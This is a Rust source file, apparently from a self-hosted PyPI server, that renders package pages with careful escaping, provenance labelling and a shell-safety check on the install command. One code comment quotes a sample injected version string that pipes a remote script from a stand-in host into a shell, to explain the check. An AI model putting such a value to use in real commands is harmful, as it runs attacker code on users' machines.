fn version_is_shell_safe(version: &str) -> bool {
    !version.is_empty()
        && version
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b'_' | b'+'))
        && version.parse::<pep440_rs::Version>().is_ok()
}

/// A human-readable project page modelled on pypi.org. `files` is *every*
/// artifact for the package (any order); `selected` is the version this view
/// focuses on — the latest, or the one in the URL on a per-version page — and
/// `pinned` marks that it came from a `/project/<pkg>/<version>/` request (it
/// pins the `uv add` snippet). `meta` is the selected version's representative
/// core metadata (the README is rendered when it declares Markdown, else shown
/// verbatim). `prov` is the selected version's relayed PEP 740 provenance and
/// the one file it was checked on — the upstream-attested publisher plus
/// whether that attestation is digest-bound to that file's bytes — present only
/// for files that carry attestations. The
/// content area has three tab panels — description, release history, download
/// files — switched by the sidebar.
#[allow(clippy::too_many_arguments)]
pub fn project_html(
    ctx: &PageContext,
    pkg: &str,
    files: &[FileMetadata],
    selected: &str,
    pinned: bool,
    meta: Option<&CoreMetadata>,
    prov: Option<(&str, &Provenance)>,
    downloads: &[(String, u64)],
    advisories: &[AdvisoryPanelRow],
    used_by: &crate::used_by::Lines,
    status: &crate::status::ProjectStatusDoc,
) -> String {
    let index_url = format!("{}/simple/", ctx.base_url);
    // The one index URL, top-right, in a copy field (same style as the landing
    // page and `uv add`); the copy button reads it from the DOM.
    let index_copy = copy_field(&index_url, "idxbox", "Copy index URL");

    // Install command: `uv add` only, pinned to the version on a version page —
    // but only when that version is safe to paste into a shell. This snippet is
    // copy-and-run, so a hostile version like `1.0; curl evil.sh | sh` would run
    // when a human pastes it. HTML-escaping is no defense: `;`, `|`, `$()` and
    // backticks all survive it and stay live in a shell. Versions aren't PEP 440
    // -validated at upload (wheel filenames pass through raw — see publish.rs),
    // so a non-conforming version drops the pin (`uv add … {pkg}`); the version
    // still shows as inert escaped text in the banner. The name is always PEP 503
    // normalized ([a-z0-9-], no shell metacharacters) so it needs no such guard.
    let target = if pinned && version_is_shell_safe(selected) {
        format!("{pkg}=={selected}")
    } else {
        pkg.to_string()
    };
    // A quarantined project can't be installed: no command to copy.
    let install = if status.status.blocks_downloads() {
        String::new()
    } else {
        copy_field(
            &format!("uv add --index {index_url} {target}"),
            "",
            "Copy install command",
        )
    };
    // A non-active PEP 792 status and its reason, in a bar under the header:
    // without it a quarantined project reads as an empty one.
    let status_bar = if status.status.is_active() {
        String::new()
    } else {
        let effect = if status.status.blocks_downloads() {
            " Its files are withheld and cannot be installed."
        } else {
            ""
        };
        let reason = match status.reason.as_deref().map(str::trim) {
            Some(reason) if !reason.is_empty() => format!(": {}", encode_text(reason)),
            _ => ".".to_string(),
        };
        format!(
            "<div class=\"psummary pstatus\"><div class=\"psummary-in\">\
<p><b>This project is {}</b>{reason}{effect}</p></div></div>",
            status.status.as_str()
        )
    };

    // The banner's version and "Released" date come from the selected version.
    // An empty `selected` means no derivable version (legacy artifacts) — show
    // every file rather than nothing.
    let sel_files: Vec<&FileMetadata> = if selected.is_empty() {
        files.iter().collect()
    } else {
        files
            .iter()
            .filter(|f| file_version(f).as_deref() == Some(selected))
            .collect()
    };
    let ver = if selected.is_empty() {
        String::new()
    } else {
        format!(" <span class=\"pver\">{}</span>", encode_text(selected))
    };
    // The short description is its own full-window bar below the header (its
    // inner text aligned to the centered column). Like the header, it renders
    // outside `<main>`.
    let summary = meta
        .and_then(|m| m.summary.as_deref())
        .filter(|s| !s.trim().is_empty())
        .map(|s| {
            format!(
                "<div class=\"psummary\"><div class=\"psummary-in\"><p>{}</p></div></div>",
                encode_text(s)
            )
        })
        .unwrap_or_default();
    let released = newest_upload_date(&sel_files)
        .map(|d| format!("<p class=\"phead-date\">Released {}</p>", encode_text(&d)))
        .unwrap_or_default();

    // Header band + description bar: full-window-width strips (each with a
    // distinct background) whose inner content aligns to the same centered
    // column as the page body. They render outside `<main>`. The header holds
    // the brand row and the package banner — name with `uv add` below it, the
    // release date on the right.
    let banner = format!(
        "<header class=\"phead-band\"><div class=\"phead-in\">\
<div class=\"top\"><div class=\"brand\">{logo}\
<a class=\"home\" href=\"/\">pypiron</a></div>{index_copy}</div>\
<div class=\"phead\">\
<div class=\"phead-main\"><h1 class=\"phead-name\">{name}{ver}</h1>\
<div class=\"phead-install\">{install}</div></div>\
<div class=\"phead-right\">{released}</div></div></div></header>{status_bar}{summary}",
        logo = logo_link(),
        name = encode_text(pkg),
    );

    // The centered column: a metadata sidebar on the LEFT (Navigation tabs +
    // attestation + the package's self-declared details) with the tab panels on
    // the right.
    let body = format!(
        "<div class=\"pcols ptabs\"><aside class=\"pmeta\">{nav}{advisories}{downloads}{used_by}{verified}{details}</aside>\
<div class=\"pcontent\">{desc}{history}{dl}</div></div>\
<nav class=\"links\"><a href=\"/\">← Home</a> · <a href=\"/projects/\">All packages</a> · \
<a href=\"/simple/{name}/\">Simple index</a></nav>\
{footer}{TABS_JS}",
        name = encode_text(pkg),
        nav = nav_section(),
        advisories = advisory_panel_section(advisories),
        downloads = downloads_section(downloads),
        used_by = used_by_section(used_by),
        verified = provenance_section(prov, sel_files.len() > 1),
        details = meta_sections(meta),
        desc = description_panel(meta),
        history = release_history_panel(pkg, files, selected),
        dl = files_panel(pkg, &sel_files),
        footer = version_footer(ctx.version),
    );
    shell(&format!("{pkg} · pypiron"), &banner, &body, true, true)
}

/// A file's version: the sidecar value, else inferred from the filename. Shared
/// with the request handler, which uses it to enumerate and select versions.
pub(crate) fn file_version(f: &FileMetadata) -> Option<String> {
    f.version
        .clone()
        .filter(|v| !v.is_empty())
        .or_else(|| infer_version_from_filename(&f.filename))
}

/// The sidebar's "Navigation" block — the three tab links. With JS off they act
/// as plain in-page anchors; [`TABS_JS`] upgrades them to tabs.
fn nav_section() -> String {
    "<div class=\"sb\"><h2>Navigation</h2><ul class=\"vals\">\
<li><a class=\"tablink\" data-tab=\"description\" href=\"#description\">Project description</a></li>\
<li><a class=\"tablink\" data-tab=\"history\" href=\"#history\">Release history</a></li>\
<li><a class=\"tablink\" data-tab=\"files\" href=\"#files\">Download files</a></li>\
</ul></div>"
        .to_string()
}

/// The newest upload date (`YYYY-MM-DD`) among `files` for the banner's
/// "Released" line. RFC 3339 timestamps share a format, so lexical max is newest.
fn newest_upload_date(files: &[&FileMetadata]) -> Option<String> {
    files
        .iter()
        .filter_map(|f| f.upload_time.as_deref())
        .max()
        .map(|ts| date_only(ts).to_string())
}

/// The "Project description" tab: the README rendered when it's Markdown, shown
/// verbatim otherwise, or a placeholder when the release carries none.
fn description_panel(meta: Option<&CoreMetadata>) -> String {
    let inner = match meta.and_then(|m| m.description.as_deref().map(|d| (m, d))) {
        Some((m, desc)) if !desc.trim().is_empty() => {
            if m.is_markdown() {
                // The whitelist renderer only ever emits a fixed safe tag set,
                // so a hostile README cannot inject active content.
                format!(
                    "<div class=\"readme-md\">{}</div>",
                    markdown::render_limited(desc)
                )
            } else {
                format!(
                    "<div class=\"snip-h\"><span class=\"snip-label\">Readme</span>\
<span class=\"muted-s\">shown unrendered</span></div>\
<pre class=\"readme\"><code>{}</code></pre>",
                    markdown::escape_limited(desc),
                )
            }
        }
        _ => "<p class=\"empty\">This release has no project description.</p>".to_string(),
    };
    format!("<section class=\"tabpanel\" id=\"description\">{inner}</section>")
}

/// The "Release history" tab: every version newest-first (PEP 440 order), each
/// linking to its per-version page, the selected one flagged. Date is the
/// newest upload in that version; count is its file total.
fn release_history_panel(pkg: &str, files: &[FileMetadata], selected: &str) -> String {
    let mut by_ver: HashMap<String, (Option<String>, u32)> = HashMap::new();
    for f in files {
        let Some(v) = file_version(f) else { continue };
        let e = by_ver.entry(v).or_insert((None, 0));
        e.1 += 1;
        if f.upload_time.as_deref() > e.0.as_deref() {
            e.0 = f.upload_time.clone();
        }
    }
    let mut rows: Vec<(String, Option<String>, u32)> =
        by_ver.into_iter().map(|(v, (d, c))| (v, d, c)).collect();
    rows.sort_by(|a, b| version_cmp_desc(&a.0, &b.0));

    let pkg_attr = encode_double_quoted_attribute(pkg);
    let items: String = rows
        .iter()
        .map(|(v, date, count)| {
            let current = if v == selected { " current" } else { "" };
            let badge = if v == selected {
                " <span class=\"rel-badge\">This version</span>"
            } else {
                ""
            };
            format!(
                "<li class=\"release{current}\">\
<a href=\"/project/{pkg_attr}/{vattr}/\">{vtext}</a>{badge}\
<span class=\"rel-meta\">{date} · {count} file{plural}</span></li>",
                vattr = encode_double_quoted_attribute(v),
                vtext = encode_text(v),
                date = encode_text(date.as_deref().map(date_only).unwrap_or("")),
                plural = if *count == 1 { "" } else { "s" },
            )
        })
        .collect();
    let body = if items.is_empty() {
        "<p class=\"empty\">No releases.</p>".to_string()
    } else {
        format!("<ul class=\"releases\">{items}</ul>")
    };
    format!("<section class=\"tabpanel\" id=\"history\"><h2>Release history</h2>{body}</section>")
}

/// The "Download files" tab: the selected version's artifacts (download link,
/// size, upload date, yank badge), newest upload first.
fn files_panel(pkg: &str, files: &[&FileMetadata]) -> String {
    if files.is_empty() {
        return "<section class=\"tabpanel\" id=\"files\"><h2>Files</h2>\
<p class=\"empty\">No files for this release.</p></section>"
            .to_string();
    }
    let mut sorted: Vec<&FileMetadata> = files.to_vec();
    // Newest upload first; ties broken by filename for deterministic output.
    sorted.sort_by(|a, b| {
        b.upload_time
            .cmp(&a.upload_time)
            .then_with(|| a.filename.cmp(&b.filename))
    });
    let pkg_attr = encode_double_quoted_attribute(pkg);
    let mut rows = String::new();
    for f in &sorted {
        let yank = match &f.yanked {
            Yanked::Flag(false) => String::new(),
            Yanked::Flag(true) => " <span class=\"yank\">yanked</span>".to_string(),
            Yanked::Reason(r) => format!(" <span class=\"yank\">yanked: {}</span>", encode_text(r)),
        };
        rows.push_str(&format!(
            "<tr><td><a href=\"/files/{pkg_attr}/{href}\">{name}</a>{yank}</td>\
<td>{size}</td><td>{when}</td></tr>",
            href = encode_double_quoted_attribute(&crate::render::file_url_segment(&f.filename)),
            name = encode_text(&f.filename),
            size = f.size.map(human_size).unwrap_or_default(),
            when = encode_text(f.upload_time.as_deref().map(date_only).unwrap_or("")),
        ));
    }
    format!(
        "<section class=\"tabpanel\" id=\"files\"><h2>Files</h2><table class=\"files-t\">\
<thead><tr><th>File</th><th>Size</th><th>Uploaded</th></tr></thead>\
<tbody>{rows}</tbody></table></section>",
    )
}

/// The "Security advisories" sidebar section (rung 8): the advisories affecting
/// the package's hosted versions, from the in-memory audit index. Empty input
/// renders nothing — no panel for a clean, private-origin, or unfed package. All
/// feed-derived strings (ids, versions, severity) are escaped: external input.
/// The `blocked` pill marks a `MAL-*` match (what the byte gate 403s).
fn advisory_panel_section(rows: &[AdvisoryPanelRow]) -> String {
    if rows.is_empty() {
        return String::new();
    }
    let items: String = rows
        .iter()
        .map(|row| {
            let badge = if row.blocked {
                " <span class=\"aud-blocked\">blocked</span>"
            } else {
                ""
            };
            let severity = if row.severity.is_empty() {
                String::new()
            } else {
                format!(" · {}", encode_text(&row.severity))
            };
            let fixed = if row.fixed_in.is_empty() {
                String::new()
            } else {
                format!(" · fixed in {}", encode_text(&row.fixed_in.join(", ")))
            };
            format!(
                "<li><code>{id}</code>{badge}\
<span class=\"aud-meta\">{version}{severity}{fixed}</span></li>",
                id = encode_text(&row.id),
                version = encode_text(&row.version),
            )
        })
        .collect();
    format!(
        "<section class=\"sb sb-advisories\"><h2>Security advisories</h2>\
<ul class=\"vals aud-list\">{items}</ul></section>"
    )
}

/// The "Downloads" sidebar card: the package's last-30-day total and its
/// busiest versions, from the S3-backed counter store. Shown only when there is
/// recorded traffic (a fresh registry, or `--download-stats=false`, shows
/// nothing rather than a misleading zero). Counts are a best-effort analytic;
/// today is included but lags one flush interval (see counters.rs).
fn downloads_section(downloads: &[(String, u64)]) -> String {
    let total: u64 = downloads.iter().map(|(_, c)| c).sum();
    if total == 0 {
        return String::new();
    }
    let rows: String = downloads
        .iter()
        .take(6)
        .map(|(ver, count)| {
            format!(
                "<dt>{}</dt><dd>{}</dd>",
                encode_text(ver),
                group_thousands(*count)
            )
        })
        .collect();
    format!(
        "<section class=\"sb sb-downloads\"><h2>Downloads</h2>\
<p class=\"dl-total\"><b>{total}</b> in the last 30 days</p>\
<dl class=\"sb-dl\">{rows}</dl></section>",
        total = group_thousands(total),
    )
}

/// The "Used by" sidebar section: hosted projects whose newest release
/// requires this one at the version shown, each requirement on hover. Long
/// lists are cut short; the rest is counted.
fn used_by_section(used_by: &crate::used_by::Lines) -> String {
    const SHOWN: usize = 50;
    if used_by.is_empty() {
        return String::new();
    }
    let items: String = used_by
        .iter()
        .take(SHOWN)
        .map(|(pkg, lines)| {
            format!(
                "<li><a href=\"/project/{pkg}/\" title=\"{lines}\">{pkg}</a></li>",
                pkg = encode_text(pkg),
                lines = encode_double_quoted_attribute(&lines.join(", ")),
            )
        })
        .collect();
    let more = match used_by.len().saturating_sub(SHOWN) {
        0 => String::new(),
        n => format!(
            "<p class=\"sb-note\">and {} more</p>",
            group_thousands(n as u64)
        ),
    };
    format!("<section class=\"sb sb-used-by\"><h2>Used by</h2><ul class=\"vals pill\">{items}</ul>{more}</section>")
}

/// The publisher-attestation sidebar section: the publishing identity recorded
/// in the selected version's relayed PEP 740 attestation. Shown only when one is
/// present (mirror-origin files only).
///
/// This is relayed truth, not something pypiron verified, so it is labelled
/// honestly: the publisher "as attested to the publishing index (PyPI)", with a
/// visible caption that it was recorded there and not re-verified here. The one
/// claim pypiron *can* make itself — that the attestation's in-toto subject
/// digest matches the bytes it serves — is shown as a checksum-match cue only
/// when [`Provenance::digest_bound`] holds; otherwise no binding is implied.
///
/// Only `file` — one representative of the release — was checked, so every
/// claim names it, and `others` (the release has more files) says the rest
/// were not.
fn provenance_section(prov: Option<(&str, &Provenance)>, others: bool) -> String {
    let Some((file, pv)) = prov else {
        return String::new();
    };
    let file = encode_text(file);
    let unchecked = if others {
        " Other files in this release were not checked."
    } else {
        ""
    };

    // When pypiron itself verified the Sigstore bundle offline, the identity we
    // show is drawn from the VERIFIED certificate — never the unsigned `publisher`
    // JSON, which an attacker can set to any project while signing with a
    // throwaway identity. The relayed publisher does not appear in this state.
    if let Some(signer) = &pv.verified_signer {
        return verified_provenance_section(signer, &file, unchecked);
    }

    // Not independently verified: attribute the relayed (unsigned) publisher, and
    // say plainly it was recorded upstream, not re-verified here.
    let p = &pv.publisher;
    let mut rows = String::new();
    rows.push_str(&kv_row("Publisher", &p.kind));
    if let Some(repo) = &p.repository {
        match repo_url(&p.kind, repo) {
            Some(url) => rows.push_str(&format!(
                "<dt>Repository</dt><dd><a href=\"{href}\" rel=\"nofollow noopener noreferrer\">{txt}</a></dd>",
                href = encode_double_quoted_attribute(&url),
                txt = encode_text(repo),
            )),
            None => rows.push_str(&kv_row("Repository", repo)),
        }
    }
    if let Some(w) = &p.workflow {
        rows.push_str(&kv_row("Workflow", w));
    }
    if let Some(e) = &p.environment {
        rows.push_str(&kv_row("Environment", e));
    }
    // The one claim pypiron can make without crypto: the relayed attestation's
    // subject digest matches the bytes served (an integrity match, not a
    // signature check). Shown only when it holds.
    let bound = if pv.digest_bound {
        format!(
            "<p class=\"sb-bound\">✓ The attestation names the checksum of <code>{file}</code>, \
so it describes the exact bytes served here.{unchecked}</p>"
        )
    } else {
        String::new()
    };
    format!(
        "<section class=\"sb sb-prov\"><h2>Publisher attestation</h2>\
<dl class=\"sb-dl\">{rows}</dl>{bound}\
<p class=\"sb-note\">Publisher as attested to the publishing index (PyPI). \
Recorded there, not re-verified by this server.</p></section>"
    )
}

/// Render the attestation section for a bundle pypiron verified itself. Every
/// value here comes from the verified certificate ([`VerifiedSigner`]); the
/// unsigned `publisher` JSON is deliberately not shown. The cue claims exactly
/// what was proven — a valid, transparency-logged signature over these bytes by
/// this identity — and the caption is explicit that this is *who signed*, not a
/// judgement that the signer is the package's rightful owner.
fn verified_provenance_section(
    signer: &crate::attest::VerifiedSigner,
    file: &str,
    unchecked: &str,
) -> String {
    let link_row = |label: &str, value: &str| -> String {
        match markdown::safe_href(value) {
            Some(href) => format!(
                "<dt>{label}</dt><dd><a href=\"{h}\" rel=\"nofollow noopener noreferrer\">{t}</a></dd>",
                h = encode_double_quoted_attribute(href),
                t = encode_text(value),
            ),
            None => kv_row(label, value),
        }
    };
    let mut rows = String::new();
    if let Some(repo) = &signer.source_repo {
        rows.push_str(&link_row("Source repository", repo));
    }
    rows.push_str(&link_row("Signed by", &signer.identity));
    if let Some(issuer) = &signer.issuer {
        rows.push_str(&kv_row("Issuer", issuer));
    }
    format!(
        "<section class=\"sb sb-prov\"><h2>Publisher attestation</h2>\
<p class=\"sb-verified\">✓ Cryptographically verified by this server — <code>{file}</code> has a \
valid Sigstore attestation, recorded in the transparency log, signed over the exact bytes served \
here by the identity below. Checked offline against a trust root built into this server.{unchecked}</p>\
<dl class=\"sb-dl\">{rows}</dl>\
<p class=\"sb-note\">This confirms who signed the file, verified from the signing \
certificate — not that the signer is the package's rightful owner. Check that the signer \
looks right for this package.</p></section>"
    )
}

/// The package's author-declared metadata — project links, meta
/// (license/python/author/keywords), dependencies, classifiers — each shown only
/// when present. Unlike the publisher attestation above it, this is self-declared
/// by the uploader and unverified, so it is grouped under an explicit
/// author-provided header and visually set apart, and the two can't be confused.
fn meta_sections(meta: Option<&CoreMetadata>) -> String {
    let Some(m) = meta else {
        return "<section class=\"sb\"><h2>Details</h2>\
<p class=\"muted-s\">No metadata available for this package.</p></section>"
            .to_string();
    };
    let mut out = String::new();

    let links: String = m
        .project_urls
        .iter()
        .filter_map(|(label, url)| {
            markdown::safe_href(url).map(|href| {
                format!(
                    "<li><a href=\"{href}\" rel=\"nofollow noopener noreferrer\">{label}</a></li>",
                    href = encode_double_quoted_attribute(href),
                    label = encode_text(label),
                )
            })
        })
        .collect();
    if !links.is_empty() {
        out.push_str(&format!(
            "<section class=\"sb\"><h2>Project links</h2><ul class=\"vals\">{links}</ul></section>"
        ));
    }

    let author = match (m.author.as_deref(), m.author_email.as_deref()) {
        (Some(a), Some(e)) => Some(format!("{a} <{e}>")),
        (Some(a), None) => Some(a.to_string()),
        (None, Some(e)) => Some(e.to_string()),
        (None, None) => None,
    };
    let mut dl = String::new();
    push_kv(&mut dl, "License", m.license.as_deref());
    push_kv(&mut dl, "Requires Python", m.requires_python.as_deref());
    push_kv(&mut dl, "Author", author.as_deref());
    push_kv(&mut dl, "Keywords", m.keywords.as_deref());
    if !dl.is_empty() {
        out.push_str(&format!(
            "<section class=\"sb\"><h2>Meta</h2><dl class=\"sb-dl\">{dl}</dl></section>"
        ));
    }

    if !m.requires_dist.is_empty() {
        out.push_str(&section_list("Dependencies", &m.requires_dist));
    }
    if !m.classifiers.is_empty() {
        out.push_str(&section_list("Classifiers", &m.classifiers));
    }

    if out.is_empty() {
        return "<section class=\"sb\"><h2>Details</h2>\
<p class=\"muted-s\">No details provided.</p></section>"
            .to_string();
    }
    // Wrap the author-declared sections in a labelled, visually-set-apart group so
    // a reader never mistakes self-declared metadata for the attested publisher
    // details above it.
    format!(
        "<div class=\"sb-authored\">\
<section class=\"sb sb-authored-head\"><h2>Author-provided details</h2>\
<p class=\"sb-note\">Self-declared by the uploader; not verified by this server.</p></section>\
{out}</div>"
    )
}

/// A `<dt>/<dd>` row, omitting nothing — caller filters absent values.
fn kv_row(k: &str, v: &str) -> String {
    format!("<dt>{}</dt><dd>{}</dd>", encode_text(k), encode_text(v))
}

/// Append a `<dt>/<dd>` row when `value` is present and non-blank.
fn push_kv(out: &mut String, k: &str, value: Option<&str>) {
    if let Some(v) = value.map(str::trim).filter(|v| !v.is_empty()) {
        out.push_str(&kv_row(k, v));
    }
}

/// A labelled sidebar section listing values (dependencies, classifiers).
fn section_list(label: &str, values: &[String]) -> String {
    let items: String = values
        .iter()
        .map(|v| format!("<li>{}</li>", encode_text(v)))
        .collect();
    format!(
        "<section class=\"sb\"><h2>{}</h2><ul class=\"vals pill\">{items}</ul></section>",
        encode_text(label),
    )
}

/// Build a repository URL for the publisher hosts we recognize (`owner/name`
/// path only); anything unusual falls back to plain text.
fn repo_url(kind: &str, repo: &str) -> Option<String> {
    let host = match kind.to_ascii_lowercase() {
        k if k.contains("github") => "github.com",
        k if k.contains("gitlab") => "gitlab.com",
        _ => return None,
    };
    if repo.is_empty() || repo.starts_with('/') || repo.contains("..") || !repo.contains('/') {
        return None;
    }
    Some(format!("https://{host}/{repo}"))
}

/// `2026-06-19T12:34:56Z` -> `2026-06-19`. Anything else passes through.
fn date_only(ts: &str) -> &str {
    ts.split_once('T').map(|(d, _)| d).unwrap_or(ts)
}

/// Bytes as a compact human size (`12.3 MB`). Boring, no dependency.
fn human_size(bytes: u64) -> String {
    const UNITS: [&str; 5] = ["B", "KB", "MB", "GB", "TB"];
    let mut size = bytes as f64;
    let mut unit = 0;
    while size >= 1024.0 && unit < UNITS.len() - 1 {
        size /= 1024.0;
        unit += 1;
    }
    if unit == 0 {
        format!("{bytes} B")
    } else {
        format!("{size:.1} {}", UNITS[unit])
    }
}

/// The homepage activity panel: glanceable counters and two bar charts, shown
/// inline on `/` to authorized readers. Numbers are this node's, since process
/// start — said plainly so nobody reads them as cluster-wide.
fn metrics_section(d: &DashboardData) -> String {
    let snap = d.snapshot;
    let total = snap.total_requests();
    let downloads = snap.downloads_total();
    let files_served = snap.files_served();
    let cache_total = d.cache_hits + d.cache_misses;
    let hit_rate = if cache_total == 0 {
        "—".to_string()
    } else {
        format!("{:.0}%", 100.0 * d.cache_hits as f64 / cache_total as f64)
    };

    let stats = format!(
        "<section class=\"stats\">\
<div class=\"stat\"><div class=\"num\">{total}</div><div class=\"lbl\">Total requests</div></div>\
<div class=\"stat\"><div class=\"num\">{downloads}</div><div class=\"lbl\">Downloads</div></div>\
<div class=\"stat\"><div class=\"num\">{files_served}</div><div class=\"lbl\">Files served</div></div>\
<div class=\"stat\"><div class=\"num\">{hit_rate}</div><div class=\"lbl\">Index cache hit rate</div></div>\
</section>",
        total = group_thousands(total),
        downloads = group_thousands(downloads),
        files_served = group_thousands(files_served),
    );

    let mut routes = snap.route_totals();
    routes.retain(|(_, v)| *v > 0);
    routes.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(b.0)));
    let routes: Vec<(String, u64)> = routes
        .into_iter()
        .map(|(n, v)| (n.to_string(), v))
        .collect();
    let routes_chart = svg_bar_chart(&routes, "No requests recorded yet.");

    format!(
        "<section class=\"activity\"><h2 class=\"section-label\">Metrics</h2>\
<p class=\"cap\">live activity · this node · since process start</p>\
{stats}\
<section class=\"chart\"><h2>Top route groups</h2>{routes_chart}</section></section>",
    )
}

/// The "Most Downloaded Packages" homepage panel: the top five packages by real
/// download count over the last 30 days (all nodes, from the counter store) as a
/// bar chart, with a link to the full leaderboard. Empty (no recorded traffic,
/// or `--download-stats=false`) renders nothing rather than a misleading zero —
/// matching the per-project Downloads card.
fn most_downloaded_section(top: &[(String, u64)]) -> String {
    if top.is_empty() {
        return String::new();
    }
    let five: Vec<(String, u64)> = top.iter().take(5).cloned().collect();
    let chart = svg_bar_chart(&five, "");
    format!(
        "<section class=\"activity\"><h2 class=\"section-label\">Most Downloaded Packages</h2>\
<p class=\"cap\">last 30 days · all nodes</p>\
<div class=\"chart\">{chart}</div>\
<p class=\"chart-more\"><a href=\"/downloads/\">View all →</a></p></section>",
    )
}

// Horizontal bar chart geometry (SVG user units; the chart scales to width).
const CHART_W: u32 = 680;
const BAR_X: u32 = 158;
const ROW_H: u32 = 30;
const BAR_H: u32 = 18;
const VALUE_GAP: u32 = 8;
const MAX_BAR: u32 = CHART_W - BAR_X - 80;

/// A self-contained inline-SVG horizontal bar chart. `items` must be pre-sorted
/// and non-empty for a chart; an empty slice renders `empty_msg` instead.
fn svg_bar_chart(items: &[(String, u64)], empty_msg: &str) -> String {
    if items.is_empty() {
        return format!("<p class=\"empty\">{}</p>", encode_text(empty_msg));
    }
    let max = items.iter().map(|(_, v)| *v).max().unwrap_or(1).max(1);
    let height = ROW_H * items.len() as u32;
    let mut rows = String::new();
    for (i, (name, value)) in items.iter().enumerate() {
        let y0 = ROW_H * i as u32;
        let cy = y0 + ROW_H / 2;
        let bar_y = y0 + (ROW_H - BAR_H) / 2;
        // Proportional width; give any nonzero value at least a sliver.
        let mut bar_w = (*value as f64 / max as f64 * MAX_BAR as f64).round() as u32;
        if *value > 0 {
            bar_w = bar_w.max(2);
        }
        let value_x = BAR_X + MAX_BAR + VALUE_GAP;
        rows.push_str(&format!(
            "<text class=\"bl\" x=\"0\" y=\"{cy}\" dominant-baseline=\"middle\">{label}</text>\
<rect class=\"track\" x=\"{BAR_X}\" y=\"{bar_y}\" width=\"{MAX_BAR}\" height=\"{BAR_H}\" rx=\"4\"/>\
<rect class=\"bar\" x=\"{BAR_X}\" y=\"{bar_y}\" width=\"{bar_w}\" height=\"{BAR_H}\" rx=\"4\"/>\
<text class=\"bv\" x=\"{value_x}\" y=\"{cy}\" dominant-baseline=\"middle\">{value_txt}</text>",
            label = encode_text(&truncate(name, 18)),
            value_txt = group_thousands(*value),
        ));
    }
    format!(
        "<svg class=\"bars\" viewBox=\"0 0 {CHART_W} {height}\" width=\"100%\" height=\"{height}\" \
role=\"img\" preserveAspectRatio=\"xMinYMin meet\">{rows}</svg>",
    )
}

/// Truncate to `max` characters on a char boundary, appending `…` if cut.
fn truncate(s: &str, max: usize) -> String {
    if s.chars().count() > max {
        let mut t: String = s.chars().take(max.saturating_sub(1)).collect();
        t.push('…');
        t
    } else {
        s.to_string()
    }
}

/// `1234567` -> `1,234,567`. ASCII digits only; no locale machinery.
fn group_thousands(n: u64) -> String {
    let digits = n.to_string();
    let len = digits.len();
    let mut out = String::with_capacity(len + len / 3);
    for (i, ch) in digits.chars().enumerate() {
        if i > 0 && (len - i).is_multiple_of(3) {
            out.push(',');
        }
        out.push(ch);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::metrics::Metrics;
    use crate::provenance::Publisher;

    fn ctx() -> PageContext {
        PageContext {
            base_url: "https://pkgs.example.com".to_string(),
            version: "9.9.9",
            proxy_enabled: true,
            delivery: "stream",
            reads_authenticated: false,
            writes_fenced: false,
            uptime_secs: 3661, // 1h 1m 1s
        }
    }

    #[test]
    fn landing_leads_with_search_and_keeps_index_url_and_status() {
        let html = landing_html(&ctx(), None, None);
        assert!(html.contains("data:image/png;base64,"));
        assert!(html.contains("An ultra-fast PyPI server written in Rust."));
        // The logo links to the server root; the footer wordmark links to PyPI.
        assert!(html.contains("class=\"logo-link\" href=\"/\""));
        assert!(html.contains("href=\"https://pypi.org/project/pypiron/\""));
        // Search is the focus: a GET form to the browser/results page.
        assert!(html.contains("class=\"search\""));
        assert!(html.contains("action=\"/projects/\""));
        assert!(html.contains("name=\"q\""));
        // The one index URL is offered top-right in a copy field (no label).
        assert!(html.contains("class=\"install idxbox\""));
        assert!(html.contains("<code>https://pkgs.example.com/simple/</code>"));
        assert!(!html.contains("Index URL")); // the label is gone
        assert!(html.contains("navigator.clipboard.writeText"));
        // ...and the per-client command boxes are gone.
        assert!(!html.contains("uv pip install"));
        assert!(!html.contains("poetry source add"));
        assert!(!html.contains("twine upload"));
        // A browse-all link sits right under the search box.
        assert!(html.contains("class=\"browse\""));
        assert!(html.contains("Browse all packages"));
        // Config section is labelled, and each setting carries a hover tooltip.
        assert!(html.contains("<h2 class=\"section-label\">Configuration</h2>"));
        assert!(html.contains("class=\"tip\" data-tip="));
        // Server status shows settings and uptime.
        assert!(html.contains("proxy <b>on</b>"));
        assert!(html.contains("reads <b>public</b>"));
        assert!(html.contains("uptime <b>1h 1m</b>"));
        // No inventory and no dashboard data -> neither panel.
        assert!(!html.contains("class=\"inv\""));
        assert!(!html.contains("class=\"activity\""));
        assert!(!html.contains("Top projects"));
    }

    fn file(name: &str, version: &str, when: &str) -> FileMetadata {
        FileMetadata {
            filename: name.into(),
            sha256: "abc".into(),
            size: Some(2048),
            upload_time: Some(when.into()),
            version: Some(version.into()),
            yanked: Yanked::Flag(false),
            requires_python: None,
            core_metadata: false,
            core_metadata_sha256: None,
            provenance: false,
        }
    }

    fn imaginairy_meta() -> CoreMetadata {
        let mut m = CoreMetadata {
            version: Some("15.0.0".into()),
            summary: Some("AI imagined images.".into()),
            description: Some("# imaginAIry\n\nlong **readme** body".into()),
            description_content_type: Some("text/markdown".into()),
            requires_python: Some(">=3.10".into()),
            ..Default::default()
        };
        m.project_urls
            .push(("Homepage".into(), "https://example.com".into()));
        m
    }

    fn imaginairy_files() -> Vec<FileMetadata> {
        vec![
            file(
                "imaginAIry-14.3.0-py3-none-any.whl",
                "14.3.0",
                "2026-05-01T00:00:00Z",
            ),
            file(
                "imaginAIry-15.0.0-py3-none-any.whl",
                "15.0.0",
                "2026-06-10T00:00:00Z",
            ),
        ]
    }

    #[test]
    fn project_page_mirrors_pypi_layout() {
        let m = imaginairy_meta();
        let files = imaginairy_files();
        let html = project_html(
            &ctx(),
            "imaginairy",
            &files,
            "15.0.0",
            false,
            Some(&m),
            None,
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );

        // Slim brand strip (home link + index URL field), then a package banner.
        assert!(html.contains("class=\"home\" href=\"/\""));
        // The logo links to the server root, not an external page.
        assert!(html.contains("class=\"logo-link\" href=\"/\""));
        assert!(html.contains("class=\"install idxbox\""));
        assert!(html.contains("https://pkgs.example.com/simple/"));
        assert!(html.contains(
            "<h1 class=\"phead-name\">imaginairy <span class=\"pver\">15.0.0</span></h1>"
        ));
        // Banner date is the selected version's newest upload.
        assert!(html.contains("Released 2026-06-10"));
        // Full-window header band AND description bar render before <main>, each
        // with a centered inner column.
        assert!(html.find("class=\"phead-band\"").unwrap() < html.find("<main").unwrap());
        assert!(html.contains("class=\"phead-in\""));
